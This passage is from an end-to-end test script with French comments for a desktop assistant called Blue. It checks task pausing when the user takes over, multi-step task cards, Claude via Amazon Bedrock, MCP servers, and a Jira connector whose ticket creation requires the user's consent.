      await app.evaluate((e, id) => { global.blueEtat.pilote.premierPlan = { app: { nom: 'frais', classe: 'WindowsForms10' }, fenetre: id, titre: 'Notes de frais' }; }, geoF.id);
      const tP = Date.now(); while (Date.now() - tP < 4000 && !(await app.evaluate(() => global.blueEtat.pilote.pause))) await attendre(150);
      await attendre(400);
      const enPause = await app.evaluate(() => global.blueEtat.pilote.pause || null);
      const bandeP = await page.evaluate(() => { const d = document.querySelector('#blueIle .blue-direct'); return d && !d.hidden ? d.textContent : ''; });
      /* le modèle répond pendant la pause : son clic attend, et n'est pas joué */
      lacher(); await attendre(1500);
      const uiaPause = await app.evaluate(() => (global.blueEtat.pilote.uia || []).slice());
      await page.evaluate(() => document.querySelector('#blueIle [data-r="compactO"]').focus()); await page.keyboard.press('ArrowDown'); await attendre(700);
      const apP = await page.evaluate(() => { const q = s => document.querySelector('#blueIle [data-r="' + s + '"]'), bs = [...((q('apActB') || (q('apArret') || {}).parentNode || document.createElement('i')).querySelectorAll('button'))].filter(b => !b.hidden && getComputedStyle(b).display !== 'none'); return { vue: window.blue.ile.view, titre: q('apT').textContent, detail: q('apD').textContent, boutons: bs.map(b => b.textContent.trim()) }; });
      /* elle repart dans Outlook, puis « Reprendre » : le clic décidé avant la pause n'est pas joué, le modèle relit la fenêtre,
         puis le refait */
      await app.evaluate((e, o) => { global.blueEtat.pilote.premierPlan = o; }, { app: OUT, fenetre: 999, titre: 'Boîte de réception - Outlook' }); await attendre(800);
      await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle [data-r="apActs"] button')].find(x => /Reprendre/.test(x.textContent)); if (b) b.click(); });
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /La note de frais est remplie et le reçu joint/.test(x.textContent)), repsD, { polling: 100, timeout: 20000 }).catch(() => {});
      const finD = (await reps()).slice(repsD).filter(t => /La note de frais est remplie/.test(t)).pop() || '';
      const uiaFin = await app.evaluate(() => (global.blueEtat.pilote.uia || []).slice()), msgs3 = ((fo.requetes[3] || {}).corps || {}).messages || [];
      const rep4 = String((msgs3.find(m => m.role === 'tool' && m.tool_call_id === 'd4') || {}).content || '');
      chk(ailleurs === null && enPause === 'collision' && /^En pause · vous êtes dans Notes de frais/.test(bandeP) && !uiaPause.some(x => /^invoquer/.test(x))
        && apP.vue === 'apercu' && /^En pause · vous êtes dans Notes de frais/.test(apP.titre) && /je reprends où j'en étais/.test(apP.detail) && JSON.stringify(apP.boutons) === JSON.stringify(['Reprendre', 'Arrêter'])
        && /^Non jouée : la personne a repris la main un moment/.test(rep4) && /relis-la/.test(rep4) && uiaFin.filter(x => x === 'invoquer:6').length === 1 && JSON.stringify(uiaFin.slice(-3)) === JSON.stringify(['arbre:' + geoF.id, 'invoquer:6', 'arbre:' + geoF.id])
        && /La note de frais est remplie et le reçu joint/.test(finD) && fo.requetes.length === 6,
        'se mettre en pause seulement quand la personne entre dans son jeu (l\'idée 3) : travailler dans une autre fenêtre ne gêne pas ; mettre devant celle où il travaille met en pause (« En pause · vous êtes dans Notes de frais », Reprendre, Arrêter) ; le geste décidé pendant ce temps n\'est pas joué, le modèle le sait et relit la fenêtre ; « Reprendre » relance là où il en était', { ailleurs, enPause, bandeP, apP, rep4: rep4.slice(0, 160), uiaPause, uiaFin, finD: finD.slice(0, 160), n: fo.requetes.length });
      fo.fermer();
      /* « Reprendre la main » (l'idée 5) : la tâche en pause, la fenêtre rendue (mise devant) ; « Continuer » rend la suite */
      let lacher2 = null; const porte2 = new Promise(r => { lacher2 = r; });
      const fo2 = await lent(tour => [[appelO('e0', 'lire_fenetre', { fenetre: geoF.id })], porte2.then(() => [appelO('e1', 'ecrire_element', { n: 2, texte: '30' })]), [appelO('e2', 'lire_fenetre', { fenetre: geoF.id })], [appelO('e3', 'terminer', { resume: 'Le montant est corrigé.' })]][Math.min(tour, 3)]);
      reglage({ ia: { service: 'gemini', url: fo2.url, dabord: false }, pilote: { mode: 'arriere-plan' } });
      await app.evaluate(() => { global.blueEtat.pilote.montrees = []; });
      const repsM = (await reps()).length;
      await dire('Prends la main et mets 30 dans le montant de la note de frais');
      const okM = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okM) await okM.evaluate(b => b.click());
      const tM = Date.now(); while (Date.now() - tM < 15000 && fo2.requetes.length < 2) await attendre(150);
      await attendre(400);
      const main = await page.evaluate(() => window.bureau.pilote.main ? window.bureau.pilote.main().catch(e => 'erreur : ' + e.message) : 'absent'); await attendre(500);
      const apresMain = await app.evaluate(() => ({ pause: global.blueEtat.pilote.pause || null, montrees: (global.blueEtat.pilote.montrees || []).slice() }));
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(700);
      const bandeM = await page.evaluate(() => { const d = document.querySelector('#blueIle .blue-direct'), a = document.querySelector('#blueIle [data-r="directAct"]'); return { direct: d && !d.hidden ? d.textContent : '', action: a && !a.hidden ? a.textContent.trim() : '' }; });
      lacher2(); await attendre(800);
      await page.evaluate(() => { const a = document.querySelector('#blueIle [data-r="directAct"]'); if (a && !a.hidden) a.click(); });
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Le montant est corrigé/.test(x.textContent)), repsM, { polling: 100, timeout: 20000 }).catch(() => {});
      const finM = (await reps()).slice(repsM).filter(t => /Le montant est corrigé/.test(t)).pop() || '';
      chk(main === true && apresMain.pause === 'main' && apresMain.montrees.length === 1 && apresMain.montrees[0] === geoF.id && /^En pause · vous avez la main dans Notes/.test(bandeM.direct) && bandeM.action === 'Continuer' && /Le montant est corrigé/.test(finM) && fo2.requetes.length === 4,
        '« Reprendre la main » (l\'idée 5) : la tâche se met en pause et la fenêtre où il travaillait est rendue (mise devant) ; la bande dit « En pause · vous avez la main dans … » avec « Continuer », qui lui rend la suite sans rien recommencer', { main, apresMain, bandeM, finM: finM.slice(0, 120), n: fo2.requetes.length });
      fo2.fermer();
      /* à l'écran (l'écran remplacé par la fenêtre d'essai) : la souris met en pause, Blue revient avec la dernière capture
         en vignette ; Échap arrête toujours, même en pause */
      const imageF = await app.evaluate(async () => (await global.essaiFrais.webContents.capturePage(undefined, { stayHidden: true })).toDataURL());
      await app.evaluate((e, u) => { global.blueEtat.pilote.ecranEssai = u; delete global.blueEtat.pilote.premierPlan; }, imageF);
      let lacher3 = null; const porte3 = new Promise(r => { lacher3 = r; });
      const fo3 = await lent(tour => [[appelO('s1', 'cliquer', { x: 400, y: 300 })], porte3.then(() => [appelO('s2', 'taper', { texte: 'ne doit pas partir' })]), [appelO('s3', 'terminer', { resume: 'Ne doit pas venir.' })]][Math.min(tour, 2)]);
      reglage({ ia: { service: 'gemini', url: fo3.url, dabord: false }, pilote: {} });
      const repsS = (await reps()).length, entreesS = await app.evaluate(() => global.blueEtat.pilote.entrees.length);
      await dire('Prends la main et écris dans la note de frais');
      const okS = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okS) await okS.evaluate(b => b.click());
      const tS = Date.now(); while (Date.now() - tS < 15000 && fo3.requetes.length < 2) await attendre(150);
      await attendre(1700);
      const avantSouris = await app.evaluate(() => ({ discret: null, pause: global.blueEtat.pilote.pause || null, halo: !!global.blueEtat.pilote.halo }));
      const pauseS = await app.evaluate(() => global.blueEtat.pilote.souris ? global.blueEtat.pilote.souris({ x: 5, y: 5 }) : 'absent');
      await attendre(900);
      const etatS = await app.evaluate(() => ({ pause: global.blueEtat.pilote.pause || null, pastille: global.blueEtat.pilote.pastille || null, halo: !!global.blueEtat.pilote.halo, vignette: global.blueEtat.pilote.vignette || 0 }));
      const pageS = await page.evaluate(() => { const d = document.querySelector('#blueIle .blue-direct'); return { discret: window.blue.discret(), direct: d && !d.hidden ? d.textContent : '' }; });
      /* (03/12/2026, le propriétaire : « les boutons et l'île se retrouvent parfois figés ; quand j'essaie de cliquer dessus,
         l'action part vers la fenêtre en dessous ») en pause, le curseur sur Blue : ses clics ne traversent plus vers la fenêtre
         de dessous (« Reprendre », « Arrêter » se cliquent) */
      await page.evaluate(() => window.bureau.traverser(false)).catch(() => {}); await attendre(200);
      const clicPause = await app.evaluate(() => global.blueEtat.traverse);
      await page.evaluate(() => window.bureau.traverser(true)).catch(() => {});
      lacher3(); await attendre(1200);
      const entreesPause = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n).filter(c => c.f === 'texte').length, entreesS);
      /* (08/12/2026) ce qui a été noté depuis le début de cette tâche, pour le dire si une frappe passe pendant la pause */
      const entreesVues = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n).map(c => c.f + (c.t ? ' « ' + String(c.t).slice(0, 30) + ' »' : '')), entreesS);
      const echapS = await app.evaluate(() => global.blueEtat.pilote.echap ? (global.blueEtat.pilote.echap(), true) : false);
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /j'arrête/.test(x.textContent)), repsS, { polling: 100, timeout: 15000 }).catch(() => {});
      const arretS = await app.evaluate(() => ({ arrets: global.blueEtat.pilote.arrets.slice(-1), halo: !!global.blueEtat.pilote.halo }));
      chk(avantSouris.pause === null && avantSouris.halo === true && pauseS === true && etatS.pause === 'souris' && etatS.pastille && etatS.pastille.quoi === 'En pause · vous avez repris la souris' && etatS.pastille.aide === 'Échap pour arrêter' && etatS.vignette > 0
        && pageS.discret === false && /^En pause · vous avez repris la souris/.test(pageS.direct) && clicPause === false && entreesPause === 0 && echapS === true && arretS.arrets[0] === 'echap' && arretS.halo === false && fo3.requetes.length === 2,
        'à l\'écran (l\'idée 3) : la souris qui bouge met la tâche en pause au lieu de l\'arrêter (le halo le dit, « Échap pour arrêter ») ; Blue revient avec la bande « En pause · vous avez repris la souris » et la dernière capture en vignette ; Blue se clique (ses clics ne traversent plus vers la fenêtre de dessous) ; la frappe décidée pendant ce temps ne part pas ; Échap arrête toujours, même en pause', { avantSouris, pauseS, etatS, pageS, clicPause, entreesPause, echapS, arretS, entreesVues, n: fo3.requetes.length });
      fo3.fermer();
      await app.evaluate(() => { delete global.blueEtat.pilote.ecranEssai; });
      /* le chef de tâche (l'idée 4) : remplir la note (une application : l'accessibilité) puis un rappel (un outil du poste) ;
         une carte, chaque morceau avec son canal ; rien ne part avant « Commencer » ; puis chacun par le sien */
      const fo4 = await lent(tour => [[appelO('c0', 'lire_fenetre', { fenetre: geoF.id })], [appelO('c1', 'ecrire_element', { n: 2, texte: '30' })], [appelO('c2', 'terminer', { resume: 'La note de frais est remplie.' })]][Math.min(tour, 2)]);
      reglage({ ia: { service: 'gemini', url: fo4.url, dabord: false }, pilote: { mode: 'arriere-plan' } });
      const repsC = (await reps()).length, rappelsAvant = await page.evaluate(async () => (await window.bureau.rappels.lister()).length);
      const carteC = await dire('Prends la main et remplis la note de frais avec 30 pour le parking, puis rappelle-moi de vérifier la note dans 10 minutes');
      const itemsC = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-coche')].map(l => l.textContent.replace(/\s+/g, ' ').trim()));
      const avantC = fo4.requetes.length;
      const okC = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okC) await okC.evaluate(b => b.click());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Les 2 étapes sont faites|je me suis arrêté/.test(x.textContent)), repsC, { polling: 100, timeout: 45000 }).catch(() => {});
      const chef = await page.evaluate(() => JSON.parse(JSON.stringify((window.blueChef || []).slice(-1)[0] || null)));
      const rappelsApres = await page.evaluate(async () => (await window.bureau.rappels.lister()).filter(r => /vérifier la note/.test(r.texte)).length);
      /* (08/12/2026) lues une fois que Blue a fini d'écrire (10 s au plus) : sur un poste chargé, la première était encore à moitié écrite */
      await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { polling: 100, timeout: 10000 }).catch(() => {});
      const repsCfin = (await reps()).slice(repsC);
      chk(/^Je fais cette tâche en 2 étapes, chacune par le moyen qui lui va \?/.test(carteC) && itemsC.length === 2 && /^1\. remplis la note de frais avec 30 pour le parking.*par l'accessibilité, en arrière-plan/.test(itemsC[0]) && /^2\. rappelle-moi de vérifier la note dans 10 minutes.*par un outil de cet ordinateur/.test(itemsC[1])
        && avantC === 0 && fo4.requetes.length === 3 && chef && JSON.stringify(chef.etapes.map(s => s.canal + ':' + s.issue)) === JSON.stringify(['fond:faite', 'poste:faite']) && rappelsApres === 1
        && repsCfin.some(t => /La note de frais est remplie/.test(t)) && repsCfin.some(t => /Les 2 étapes sont faites/.test(t)),
        'un chef de tâche (l\'idée 4) : une tâche en deux morceaux qui vont à deux canaux se montre sur une carte, chacun avec le sien (l\'accessibilité en arrière-plan, un outil de cet ordinateur) ; rien ne part avant « Commencer » ; puis le premier par l\'accessibilité, le second par l\'outil des rappels, dans l\'ordre', { carteC: carteC.slice(0, 200), itemsC, avantC, n: fo4.requetes.length, chef, rappelsAvant, rappelsApres, fin: repsCfin.slice(-3).map(t => t.slice(0, 100)) });
      fo4.fermer();
      /* (08/12/2026) le rappel de la tâche retiré : laissé, il sonnait dix minutes plus tard au milieu d'une autre partie
         (une phrase lue était le rappel, une carte n'était plus la dernière du fil) */
      await page.evaluate(async () => { for (const r of await window.bureau.rappels.lister()) if (/vérifier la note/.test(r.texte)) { try { await window.bureau.rappels.annuler(r.id); } catch (e) { } } });
      await app.evaluate(() => { delete global.blueEtat.pilote.fond; delete global.blueEtat.pilote.premierPlan; if (global.essaiFrais) global.essaiFrais.destroy(); });
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ CLAUDE SUR AMAZON BEDROCK (LA DISCUSSION, LE PILOTAGE)');
    {
      /* blue.json choisit Bedrock pour la discussion et pour le pilotage ; la région se donne une fois (« bedrock ») ;
         l'adresse est celle du faux service (comme une passerelle, sur le poste) ; le jeton ne vient que du fichier
         ~/.blue/bedrock.cle, jamais de blue.json ni de la page */
      const adresse = 'http://127.0.0.1:' + fauxClaude.address().port + '/anthropic', jeton = path.join(tmp, '.blue', 'bedrock.cle');
      const lesReps = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const etats = () => page.evaluate(async () => ({ ia: (await window.bureau.ia.etat()).ia, pilote: await window.bureau.pilote.etat() })).catch(e => ({ erreur: String(e && e.message || e), pilote: {} }));
      try { fs.unlinkSync(jeton); } catch (e) { }
      reglage({ ia: { service: 'bedrock', url: adresse, modeles: ['claude-opus-5-5'] }, pilote: { service: 'bedrock', url: adresse }, bedrock: { region: 'eu-west-3' } });
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      const avantC = claude.requetes.length, avantM = recus.length;
      /* sans identité AWS : l'IA n'est pas prête, le pilotage dit quoi poser, rien ne part */
      const sans = await etats();
      const ditSans = await dire('Prends la main et regarde ce qui est à l\'écran');
      fs.mkdirSync(path.dirname(jeton), { recursive: true }); fs.writeFileSync(jeton, 'jeton-du-poste\n');
      const avec = await etats(), rienParti = claude.requetes.length === avantC;
      /* la discussion : une demande qu'aucune règle ne prend part vers Bedrock, le nom du fichier masqué comme toujours */
      fs.writeFileSync(path.join(docs, 'note-bedrock.txt'), 'contenu secret\n');
      claude.scenario = () => [{ type: 'text', text: JSON.stringify({ reponse: 'Bedrock a répondu.', choix: 0 }) }];
      await dire('Peux-tu donner à note-bedrock.txt le nom autre-bedrock.txt ?'); r = await lireFin(/Bedrock a répondu\./);
      const qd = claude.requetes[avantC] || { corps: {}, chemin: '' }, cd = qd.corps, envoye = JSON.stringify(cd.messages || '');
      chk(sans.ia === false && sans.pilote.bedrock === true && sans.pilote.cle === false && sans.pilote.pret === false && /par Amazon Bedrock, il me faut une identité AWS/.test(ditSans) && /bedrock\.cle/.test(ditSans) && rienParti
        && avec.ia === true && avec.pilote.pret === true && avec.pilote.service === 'Amazon Bedrock, eu-west-3' && avec.pilote.modele === 'anthropic.claude-opus-5-5'
        && /Bedrock a répondu\./.test(r) && /^\/anthropic\/v1\/messages/.test(qd.chemin) && qd.cle === 'jeton-du-poste' && cd.model === 'anthropic.claude-opus-5-5' && Array.isArray(cd.system) && /FICHIER_1/.test(envoye) && !/note-bedrock|contenu secret/.test(JSON.stringify(cd)) && recus.length === avantM,
        'la discussion sur Amazon Bedrock, réglée dans blue.json : sans identité AWS l\'IA n\'est pas prête et le pilotage dit quoi poser, rien ne part ; avec le jeton du poste (~/.blue/bedrock.cle), la demande part vers Bedrock (son API Messages, le modèle au préfixe « anthropic. »), le nom du fichier toujours masqué',
        { sans, ditSans, avec, rienParti, r, chemin: qd.chemin, cle: qd.cle, modele: cd.model, envoye: envoye.slice(-400), autreService: recus.length - avantM });
      /* le pilotage : la carte dit où partent les captures ; puis le toolset, par le client de Bedrock */
      claude.scenario = () => [{ type: 'text', text: 'Rien à faire sur cet écran.' }];
      const avantP = claude.requetes.length;
      const carteB = await dire('Prends la main et regarde ce qui est à l\'écran');
      const okB = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okB) await okB.evaluate(b => b.click());
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Rien à faire sur cet écran\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 30000, polling: 200 }).catch(() => {});
      await attendre(500);
      const qp = claude.requetes[avantP] || { corps: {}, chemin: '', beta: '' }, finB = (await lesReps()).filter(t => /Rien à faire sur cet écran\./.test(t)).pop() || '';
      chk(/captures d'écran partent vers Claude \(Amazon Bedrock, eu-west-3\)/.test(carteB) && claude.requetes.length === avantP + 1 && /^\/anthropic\/v1\/messages/.test(qp.chemin) && qp.cle === 'jeton-du-poste' && qp.corps.model === 'anthropic.claude-opus-5-5'
        && qp.corps.fallbacks === undefined && /fallback-credit-2026-07-01/.test(qp.beta) && (qp.corps.tools || []).some(t => t.type === 'computer_toolset_20260801') && /Pour cette tâche :/.test(finB) && recus.length === avantM,
        'le pilotage sur Amazon Bedrock : la carte dit que les captures partent vers Claude par Amazon Bedrock et sa région ; à « Commencer », le toolset part par le client de Bedrock, avec le jeton du poste et le repli côté client',
        { carteB, n: claude.requetes.length - avantP, chemin: qp.chemin, cle: qp.cle, modele: qp.corps.model, beta: qp.beta, finB });
      claude.scenario = null; reglage(); try { fs.unlinkSync(jeton); } catch (e) { } try { fs.unlinkSync(path.join(docs, 'note-bedrock.txt')); } catch (e) { }
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    }

    console.log('═══ LES SERVEURS MCP DANS LE PILOTAGE (L\'APPLICATION)');
    {
      /* le propriétaire, 18/11/2026. blue.json règle Edge (« mcp »: ["edge"]) ; en essai sa commande est le faux serveur
         (BLUE_BUREAU_MCP), sa liste d'outils et ses garde-fous gardés. La carte dit ce qui part ; à « Commencer », le
         serveur démarre, sans les secrets de Blue, et ses outils partent vers Claude avec le toolset ; la tâche suivante le
         reprend tel quel (une seule poignée de main) ; retiré des réglages, il s'arrête à la tâche d'après */
      const jA = path.join(tmp, 'mcp-journal.jsonl'), jAL = () => { try { return fs.readFileSync(jA, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)); } catch (e) { return []; } };
      const lesRepsM = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const tacheM = async (fin) => {
        const carte = await dire('Prends la main et lis la page ouverte dans le navigateur');
        const okM = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
        if (okM) await okM.evaluate(b => b.click());
        await page.waitForFunction(re => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => new RegExp(re).test(x.textContent)), fin.source, { timeout: 30000, polling: 200 }).catch(() => {});
        /* la fin se lit une fois écrite (« Sans mes outils MCP » vient après le compte de la tâche) */
        await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { timeout: 15000, polling: 100 }).catch(() => {});
        await attendre(500);
        return { carte: carte, fin: (await lesRepsM()).filter(t => fin.test(t)).pop() || '' };
      };
      try { fs.unlinkSync(jA); } catch (e) { }
      reglage({ mcp: ['edge'] });
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      const etatM = await page.evaluate(() => window.bureau.pilote.etat()).catch(e => ({ erreur: e.message }));
      const avantCM = claude.requetes.length;
      claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_mcp1', name: 'edge__browser_snapshot', input: {} }] : [{ type: 'text', text: 'Page lue dans Edge.' }];
      const t1 = await tacheM(/Page lue dans Edge\.[^]*Pour cette tâche :/);
      const q1 = claude.requetes[avantCM] || { corps: {} }, q2 = claude.requetes[avantCM + 1] || { corps: {} };
      const res1 = ((q2.corps.messages || []).slice(-1)[0] || {}).content || [], txt1 = JSON.stringify(res1);
      const avantCM2 = claude.requetes.length;
      const t2 = await tacheM(/Page lue dans Edge\.[^]*Pour cette tâche :/);
      const j2 = jAL(), demarres = await app.evaluate(() => global.blueEtat.mcp.demarres.slice());
      chk(etatM.cle === true && JSON.stringify(etatM.mcp) === '["Edge"]' && /captures d'écran partent vers Claude \([^)]*\), avec ce que lisent mes outils MCP \(Edge\) : le texte et la structure des fenêtres et des pages ; rien d'autre\./.test(t1.carte)
        && (q1.corps.tools || []).some(t => t.name === 'edge__browser_snapshot') && !(q1.corps.tools || []).some(t => /evaluate|file_upload/.test(t.name || '')) && (q1.corps.tools || []).some(t => t.type === 'computer_toolset_20260801')
        && /textbox \\"Nom\\"/.test(txt1) && /Page lue dans Edge\./.test(t1.fin) && !/Sans mes outils MCP/.test(t1.fin) && claude.requetes.length - avantCM2 === 2 && /Page lue dans Edge\./.test(t2.fin)
        && j2.filter(x => x.quoi === 'initialize').length === 1 && j2.filter(x => x.quoi === 'appel' && x.outil === 'browser_snapshot').length === 2 && JSON.stringify((j2.find(x => x.quoi === 'lance') || {}).secrets) === '[]' && demarres.filter(n => n === 'edge').length === 2,
        'les serveurs MCP réglés dans blue.json : la carte du pilotage dit que ce que lisent ses outils part aussi vers Claude ; à « Commencer », Edge (Playwright MCP) démarre sans les secrets de Blue, ses outils permis partent avec le toolset, et sa réponse revient à Claude ; la tâche suivante le reprend sans le relancer',
        { etatM, carte: t1.carte.slice(0, 260), outils: (q1.corps.tools || []).map(t => t.name || t.type), txt1: txt1.slice(0, 200), fin1: t1.fin.slice(0, 200), fin2: t2.fin.slice(0, 120), n2: claude.requetes.length - avantCM2, journal: j2.map(x => x.quoi + (x.outil ? ':' + x.outil : '')), demarres });
      /* retiré des réglages : à la tâche d'après, il s'arrête ; un serveur qui ne démarre pas laisse la tâche se faire sans lui, et c'est dit */
      reglage({ mcp: { edge: false, autre: { commande: path.join(tmp, 'absent-mcp'), outils: ['lire'] } } });
      claude.scenario = () => [{ type: 'text', text: 'Rien à lire ici.' }];
      const t3 = await tacheM(/Rien à lire ici\.[^]*Pour cette tâche :/);
      await attendre(2500);
      const j3 = jAL();
      chk(j3.some(x => x.quoi === 'fin') && /Rien à lire ici\./.test(t3.fin) && /Sans mes outils MCP : autre : « [^»]*absent-mcp » est introuvable sur ce poste/.test(t3.fin),
        'retiré des réglages, le serveur MCP s\'arrête à la tâche suivante ; un serveur qui ne démarre pas laisse la tâche se faire sans lui, et Blue le dit à la fin', { fin3: t3.fin.slice(0, 400), journal: j3.map(x => x.quoi).slice(-4) });
      claude.scenario = null; reglage();
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    }

    console.log('═══ LES CONNECTEURS DANS L\'APPLICATION (JIRA, SANS ÉCRAN)');
    {
      /* le propriétaire, 18/11/2026. blue.json règle Jira (« mcp »: { « jira »: { « url » } }, ici le faux serveur, sur le
         poste) : une demande qui le nomme montre une carte (ce qui part vers Claude, la connexion dans le navigateur) ; à
         « Commencer », la page de connexion s'ouvre (l'essai la suit), Claude n'a que les outils de Jira, sans écran : la
         lecture passe, une création attend l'accord (refusée ici : rien n'est créé) ; la réponse reste sur le poste, et rien
         ne part vers l'IA de la discussion. Puis « connecte-moi », « déconnecte-moi » */
      let FD = null; try { FD = require('./faux-mcp-distant.cjs'); } catch (e) { }
      const fd = FD ? FD.creer() : null; if (fd) await fd.ecouter();
      reglage({ mcp: { jira: { url: fd ? fd.url() : 'http://127.0.0.1:9/mcp' } } });
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      const avantC = claude.requetes.length, avantR = recus.length, avantX = await app.evaluate(() => (global.blueEtat.mcp.connexions || []).length);
      claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_j1', name: 'jira__searchIssues', input: { jql: 'assignee = currentUser() AND status = Open' } }]
        : tour === 1 ? [{ type: 'tool_use', id: 'toolu_j2', name: 'jira__createIssue', input: { project: 'BLUE', summary: 'Relancer le client' } }]
        : [{ type: 'text', text: 'Vous avez deux tickets ouverts : BLUE-12 et BLUE-15.' }];
      const carteJ = await dire('Dans Jira, quels sont mes tickets ouverts ?');
      const okJ = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okJ) await okJ.evaluate(b => b.click());
      let adresseJ = '';
      for (let i = 0; i < 100 && !adresseJ; i++) { await attendre(100); adresseJ = await app.evaluate((e, n) => (global.blueEtat.mcp.connexions || [])[n] || '', avantX).catch(() => ''); }
      const retourJ = adresseJ ? await suivre(adresseJ) : { statut: 0, texte: '' };
      const nonJ = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 20000 }).catch(() => null);
      const accordJ = nonJ ? await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '') : '';
      if (nonJ) await nonJ.evaluate(b => b.click());
      await repFinie(/Vous avez deux tickets ouverts : BLUE-12 et BLUE-15\.[^]*Pour cette demande :/, 30000);
      const finJ = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      const rqJ = claude.requetes.slice(avantC), cJ = (rqJ[0] || {}).corps || {}, outilsJ = (cJ.tools || []).map(t => t.name || t.type), mJ = JSON.stringify((cJ.messages || [])[0] || {});
      const resJ = id => { for (const r of rqJ) for (const m of (r.corps.messages || [])) for (const b of (Array.isArray(m.content) ? m.content : [])) if (b.type === 'tool_result' && b.tool_use_id === id) return b; return null; };
      const appelsJ = fd ? fd.etat.appels.map(x => x.outil + ':' + x.jeton.slice(0, 6)) : [];
      chk(/Je confie cette demande à Claude \([^)]*\), avec Jira \?/.test(carteJ) && /ce que Jira lui renvoie partent vers Claude ; rien d'autre de cet ordinateur/.test(carteJ) && /votre navigateur s'ouvre pour vous connecter à Jira/.test(carteJ)
        && !!adresseJ && /code_challenge_method=S256/.test(adresseJ) && retourJ.statut === 200 && /Blue est connecté à Jira/.test(retourJ.texte)
        && /Je peux faire « Créer un ticket » dans Jira \?/.test(accordJ) && /project : BLUE ; summary : Relancer le client/.test(accordJ)
        && /Vous avez deux tickets ouverts : BLUE-12 et BLUE-15\./.test(finJ) && /Pour cette demande : 1 appel à vos outils, environ/.test(finJ)
        && outilsJ.length === 4 && outilsJ.every(n => /^jira__/.test(n)) && !/"image"/.test(mJ) && /La demande : Dans Jira, quels sont mes tickets ouverts \?/.test(mJ)
        && !!resJ('toolu_j2') && resJ('toolu_j2').is_error && appelsJ.join() === 'searchIssues:acces-' && recus.length === avantR,
        'un connecteur réglé (Jira) : la carte dit ce qui part vers Claude et que la connexion se fait dans le navigateur ; à « Commencer », la page de connexion s\'ouvre (PKCE), Claude n\'a que les outils de Jira, sans écran ; la lecture passe, la création attend l\'accord avec ses arguments, et refusée, rien n\'est créé ; la réponse et son compte restent sur le poste ; rien ne part vers l\'IA de la discussion',
        { carte: carteJ.slice(0, 400), adresseJ: adresseJ.slice(0, 120), retour: retourJ.statut, accordJ: accordJ.slice(0, 200), fin: finJ.slice(0, 300), outilsJ, mJ: mJ.slice(0, 200), appelsJ, recus: recus.length - avantR });
      claude.scenario = null;
      const dejaJ = await dire('Connecte-moi à Jira');
      const carteD = await dire('Déconnecte-moi de Jira'); const finD = await confirmer();
      const etatD = await page.evaluate(() => window.bureau.connecteurs.etat()).catch(e => ({ erreur: e.message }));
      const carteJ2 = await dire('Dans Jira, quels sont mes tickets ouverts ?');
      const nonJ2 = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 8000 }).catch(() => null); if (nonJ2) await nonJ2.evaluate(b => b.click());
      await attendre(800);
      /* se connecter à la demande : la carte, puis la page de connexion (l'essai la suit), et la fin dite ensuite */
      const avantX2 = await app.evaluate(() => (global.blueEtat.mcp.connexions || []).length);
      const carteCo = await dire('Connecte-moi à Jira');
      const okCo = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); if (okCo) await okCo.evaluate(b => b.click());
      let adresseCo = '';
      for (let i = 0; i < 100 && !adresseCo; i++) { await attendre(100); adresseCo = await app.evaluate((e, n) => (global.blueEtat.mcp.connexions || [])[n] || '', avantX2).catch(() => ''); }
      if (adresseCo) await suivre(adresseCo);
      await repFinie(/je suis connecté à Jira/, 15000);
      const finCo = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
